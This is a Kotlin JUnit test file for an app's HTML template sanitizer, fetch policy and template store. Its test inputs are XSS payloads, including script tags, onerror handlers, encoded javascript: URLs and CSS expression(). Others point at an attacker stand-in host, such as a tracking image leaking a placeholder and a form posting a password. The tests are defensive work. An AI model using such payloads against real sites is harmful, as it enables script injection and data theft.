package io.github.cfmulti.cf_multi.ui.template

import io.github.cfmulti.cf_multi.core.InMemoryKvStore
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * Attack-vector tests for the template system: templates are untrusted
 * input. Pure JVM (no Robolectric) — sanitizer/fetcher/store/state machine
 * have no Android dependencies. Mirrored by a local kotlinc harness.
 */
class TemplateSystemTest {

    private fun data(vararg pairs: Pair<String, String>): TemplateData =
        TemplateData.from(mapOf(*pairs)).first

    private fun render(src: String, d: TemplateData = data("note" to "hi")): RenderedTemplate =
        TemplateSanitizer.render(src, d)

    // ---- active content -------------------------------------------------

    @Test fun scriptStrippedWithSubtree() {
        val r = render("<div>ok</div><script>alert(1)</script><p>after</p>")
        assertFalse(r.html.contains("alert"))
        assertFalse(r.html.contains("<script"))
        assertTrue(r.html.contains("ok") && r.html.contains("after"))
        assertTrue("script" in r.report.strippedTags)
    }

    @Test fun eventHandlersStripped() {
        val r = render("<div onclick=\"x()\" onmouseover='y()'>t</div><img src=\"x\" onerror=\"pwn()\">")
        assertFalse(r.html.contains("onclick"))
        assertFalse(r.html.contains("onerror"))
        assertFalse(r.html.contains("pwn"))
    }

    @Test fun javascriptHrefStrippedIncludingEntityEncoded() {
        for (href in listOf(
            "javascript:alert(1)", "JaVaScRiPt:alert(1)",
            "java&#115;cript:alert(1)", " javascript:alert(1)",
            "vbscript:msgbox", "data:text/html,<script>alert(1)</script>",
            "//evil.example/x", "http://example.com/",
        )) {
            val r = render("<a href=\"$href\">x</a>")
            assertFalse("href=$href -> ${r.html}", r.html.contains("href="))
        }
        val ok = render("<a href=\"https://example.com/t\">x</a><a href=\"#frag\">y</a>")
        assertTrue(ok.html.contains("href=\"https://example.com/t\""))
        assertTrue(ok.html.contains("rel=\"noopener noreferrer\""))
        assertTrue(ok.html.contains("href=\"#frag\""))
    }

    @Test fun iframeObjectEmbedFormBaseMetaStripped() {
        val r = render(
            "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example\">" +
                "<base href=\"https://evil.example/\">" +
                "<iframe src=\"https://evil.example\"></iframe>" +
                "<object data=\"x.swf\"></object><embed src=\"x.swf\">" +
                "<form action=\"https://evil.example\"><input name=\"pw\"></form>" +
                "<p>keep</p>",
        )
        for (bad in listOf("refresh", "evil.example", "<iframe", "<object", "<embed", "<form", "<input", "<base")) {
            assertFalse("$bad in ${r.html}", r.html.contains(bad))
        }
        assertTrue(r.html.contains("keep"))
        // Our own CSP meta is present; template meta is not.
        assertTrue(r.html.contains("default-src 'none'"))
    }

    @Test fun srcdocFormactionXlinkStripped() {
        val r = render(
            "<div srcdoc=\"<script>1</script>\" formaction=\"https://evil.example\" " +
                "xlink:href=\"javascript:1\" xmlns:xlink=\"urn:x\">t</div>",
        )
        assertFalse(r.html.contains("srcdoc"))
        assertFalse(r.html.contains("formaction"))
        assertFalse(r.html.contains("xlink"))
    }

    @Test fun svgAndMathDropped() {
        val r = render("<svg><a xlink:href=\"javascript:1\"><text>x</text></a></svg><math><mi>x</mi></math><p>k</p>")
        assertFalse(r.html.contains("<svg"))
        assertFalse(r.html.contains("javascript"))
        assertTrue(r.html.contains("k"))
    }

    @Test fun linkStylesheetDropped() {
        val r = render("<link rel=\"stylesheet\" href=\"https://evil.example/x.css\"><p>k</p>")
        assertFalse(r.html.contains("evil.example"))
        assertFalse(r.html.contains("<link"))
    }

    @Test fun remoteImgDroppedDataImgKept() {
        val remote = render("<img src=\"https://evil.example/track.gif?note={{note}}\" alt=\"a\">")
        assertFalse(remote.html.contains("evil.example"))
        assertFalse(remote.html.contains("src="))
        val dataImg = render("<img src=\"data:image/png;base64,iVBORw0KGgo=\" alt=\"a\">")
        assertTrue(dataImg.html.contains("data:image/png;base64,iVBORw0KGgo="))
        val svgImg = render("<img src=\"data:image/svg+xml;base64,PHN2Zz4=\">")
        assertFalse(svgImg.html.contains("svg+xml"))
    }

    // ---- CSS ------------------------------------------------------------

    @Test fun cssImportExternalUrlExpressionStripped() {
        val r = render(
            "<style>@import url(https://evil.example/x.css);" +
                ".a{background:url(https://evil.example/t.gif);color:red}" +
                ".b{width:expression(alert(1))}" +
                ".c{behavior:url(x.htc);-moz-binding:url(x.xml)}" +
                "@font-face{font-family:x;src:url(https://evil.example/f.woff)}" +
                ".d{color:blue}</style><div class=\"a d\">t</div>",
        )
        assertFalse(r.html.contains("evil.example"))
        assertFalse(r.html.contains("@import"))
        assertFalse(r.html.contains("expression"))
        assertFalse(r.html.contains("behavior"))
        assertFalse(r.html.contains("@font-face"))
        assertTrue(r.html.contains("color:red"))
        assertTrue(r.html.contains("color:blue"))
    }

    @Test fun cssDataImageUrlKept() {
        val r = render("<style>.a{background-image:url(data:image/png;base64,iVBORw0KGgo=)}</style><div class=\"a\">t</div>")
        assertTrue(r.html.contains("data:image/png;base64,iVBORw0KGgo="))
    }

    @Test fun cssFixedRewrittenAndZIndexDropped() {
        val r = render("<div style=\"position:fixed;top:0;z-index:99999;color:red\">t</div>")
        assertTrue(r.html.contains("position:static"))
        assertFalse(r.html.contains("fixed"))
        assertFalse(r.html.contains("z-index"))
        assertTrue(r.html.contains("color:red"))
    }

    @Test fun cssUnknownPropertyDroppedMediaKept() {
        val r = render(
            "<style>@media (max-width:600px){.a{color:green;made-up-prop:1}}" +
                ".b{color:red}</style><div class=\"a\">t</div>",
        )
        assertTrue(r.html.contains("@media (max-width:600px)"))
        assertTrue(r.html.contains("color:green"))
        assertFalse(r.html.contains("made-up-prop"))
    }

    @Test fun styleBreakoutImpossible() {
        val r = render("<style>.a{color:red}</style><script>alert(1)</script><p>k</p>")
        assertFalse(r.html.contains("alert"))
        assertTrue(r.html.contains("color:red"))
    }

    // ---- placeholders ---------------------------------------------------

    @Test fun placeholderValueEscaped() {
        val d = data("note" to "<script>alert(1)</script>\"'&")
        val r = render("<div>{{note}}</div>", d)
        assertFalse(r.html.contains("<script>alert"))
        assertTrue(r.html.contains("&lt;script&gt;alert(1)&lt;/script&gt;"))
    }

    @Test fun placeholderInValueNotRescanned() {
        val d = data("note" to "{{email}}", "email" to "a@b.example")
        val r = render("<div>{{note}}</div>", d)
        assertTrue(r.html.contains("{{email}}"))
        assertFalse(r.html.contains("a@b.example"))
    }

    @Test fun unknownAndSecretPlaceholdersEmptyAndReported() {
        val r = render("<div>[{{token}}][{{cookie}}][{{password}}][{{nope}}]</div>")
        assertTrue(r.html.contains("[][][][]"))
        assertEquals(
            setOf("token", "cookie", "password", "nope"),
            r.report.unknownPlaceholders.toSet(),
        )
    }

    @Test fun placeholderInAttributeNeverSubstituted() {
        val d = data("note" to "x\" onclick=\"pwn()")
        val r = render("<div title=\"{{note}}\">t</div>", d)
        assertFalse(r.html.contains("onclick"))
        assertFalse(r.html.contains("title="))
    }

    @Test fun dataAllowlistDropsSecretsAndBadNumbers() {
        val (d, dropped) = TemplateData.from(
            mapOf(
                "note" to "n", "token" to "SECRET", "cookie" to "c",
                "workersUsed" to "123", "workersLimit" to "1;drop",
                "quotaPercent" to "42%",
            ),
        )
        assertEquals(setOf("token", "cookie", "workersLimit"), dropped.toSet())
        assertEquals("123", d.values["workersUsed"])
        assertNull(d.values["token"])
    }

    @Test fun malformedHtmlStillWellFormed() {
        val r = render("<div><span>unclosed<p>para</div> stray </b> < 3")
        assertTrue(r.html.contains("unclosed"))
        assertTrue(r.html.endsWith("</body></html>"))
        assertFalse(r.html.contains("</b>"))
    }

    // ---- fetch policy ---------------------------------------------------

    private fun transport(vararg responses: RawResponse): TemplateTransport {
        val queue = ArrayDeque(responses.toList())
        return TemplateTransport { queue.removeFirst() }
    }

    private fun ok(body: String, ct: String? = "text/html") =
        RawResponse(200, ct, null, body.toByteArray(Charsets.UTF_8))

    @Test fun httpFetchRejected() {
        val r = TemplateFetcher.fetch("http://example.com/t.html", transport(ok("<p>x</p>")))
        assertTrue(r is TemplateFetchResult.Rejected)
    }

    @Test fun redirectToHttpRejectedHttpsRedirectOk() {
        val toHttp = TemplateFetcher.fetch(
            "https://example.com/t",
            transport(RawResponse(302, null, "http://example.com/t", ByteArray(0))),
        )
        assertTrue(toHttp is TemplateFetchResult.Rejected)
        val toHttps = TemplateFetcher.fetch(
            "https://example.com/t",
            transport(
                RawResponse(302, null, "/t2", ByteArray(0)),
                ok("<p>hi</p>"),
            ),
        )
        assertTrue(toHttps is TemplateFetchResult.Ok)
    }

    @Test fun oversizeAndBadContentTypeRejected() {
        val big = ByteArray(TemplateLimits.MAX_SOURCE_BYTES + 1) { 'a'.code.toByte() }
        val r1 = TemplateFetcher.fetch(
            "https://example.com/t",
            transport(RawResponse(200, "text/html", null, big)),
        )
        assertTrue(r1 is TemplateFetchResult.Rejected)
        val r2 = TemplateFetcher.fetch(
            "https://example.com/t",
            transport(ok("<p>x</p>", ct = "application/octet-stream")),
        )
        assertTrue(r2 is TemplateFetchResult.Rejected)
    }

    @Test fun shaPinMismatchRejectedMatchOk() {
        val body = "<p>hi</p>".toByteArray(Charsets.UTF_8)
        val sha = TemplateFetcher.sha256Hex(body)
        val bad = TemplateFetcher.validateBody(body, "https://e.example", pinnedSha256 = "0".repeat(64))
        assertTrue(bad is TemplateFetchResult.Rejected)
        val good = TemplateFetcher.validateBody(body, "https://e.example", pinnedSha256 = sha)
        assertTrue(good is TemplateFetchResult.Ok)
        assertEquals(sha, (good as TemplateFetchResult.Ok).candidate.sha256)
    }

    @Test fun credentialUrlRejected() {
        val r = TemplateFetcher.fetch("https://user:pass@example.com/t", transport(ok("<p>x</p>")))
        assertTrue(r is TemplateFetchResult.Rejected)
    }

    // ---- store + lifecycle ----------------------------------------------

    private fun candidate(html: String): TemplateCandidate =
        (TemplateFetcher.validateBody(html.toByteArray(Charsets.UTF_8), "https://e.example/t")
            as TemplateFetchResult.Ok).candidate

    @Test fun previewDoesNotEnableEnableIsExplicit() {
        val kv = InMemoryKvStore()
        val mgr = TemplateManager(TemplateStore(kv))
        val d = data("note" to "n")
        mgr.stage(candidate("<div>CUSTOM {{note}}</div>"))
        val preview = mgr.preview(d)
        assertNotNull(preview)
        assertTrue(preview!!.html.contains("CUSTOM"))
        // Preview alone must not change the enabled template.
        assertEquals(BUILTIN_TEMPLATE_ID, mgr.renderEnabled(d).templateId)
        assertTrue(mgr.enableStaged())
        val enabled = mgr.renderEnabled(d)
        assertFalse(enabled.usedFallback)
        assertTrue(enabled.rendered.html.contains("CUSTOM"))
        // Rollback returns to builtin.
        mgr.rollbackToBuiltin()
        assertEquals(BUILTIN_TEMPLATE_ID, mgr.renderEnabled(d).templateId)
    }

    @Test fun fallbackRenderWhenNothingEnabled() {
        val mgr = TemplateManager(TemplateStore(InMemoryKvStore()))
        val out = mgr.renderEnabled(data("note" to "hello", "workersUsed" to "5", "workersLimit" to "100"))
        assertEquals(BUILTIN_TEMPLATE_ID, out.templateId)
        assertTrue(out.rendered.html.contains("hello"))
        assertTrue(out.rendered.html.contains("5 / 100"))
    }

    @Test fun corruptStoreFailsClosedToBuiltin() {
        val kv = InMemoryKvStore()
        kv.write(TemplateStore.KEY, "{not json")
        val mgr = TemplateManager(TemplateStore(kv))
        assertEquals(BUILTIN_TEMPLATE_ID, mgr.renderEnabled(data()).templateId)
        // Tampered body (sha mismatch vs stored pin) also fails closed.
        val c = candidate("<div>CUSTOM</div>")
        TemplateStore(kv).save(TemplateState(enabledId = c.id, custom = c))
        val tampered = kv.read(TemplateStore.KEY)!!.replace("CUSTOM", "PWNED!")
        kv.write(TemplateStore.KEY, tampered)
        val out = mgr.renderEnabled(data("note" to "n"))
        assertEquals(BUILTIN_TEMPLATE_ID, out.templateId)
        assertFalse(out.rendered.html.contains("PWNED"))
    }

    @Test fun oversizeRenderRejected() {
        val big = "<p>" + "a".repeat(TemplateLimits.MAX_SOURCE_BYTES) + "</p>"
        try {
            TemplateSanitizer.render(big, data())
            throw AssertionError("expected oversize rejection")
        } catch (e: IllegalArgumentException) {
            // expected
        }
    }
}
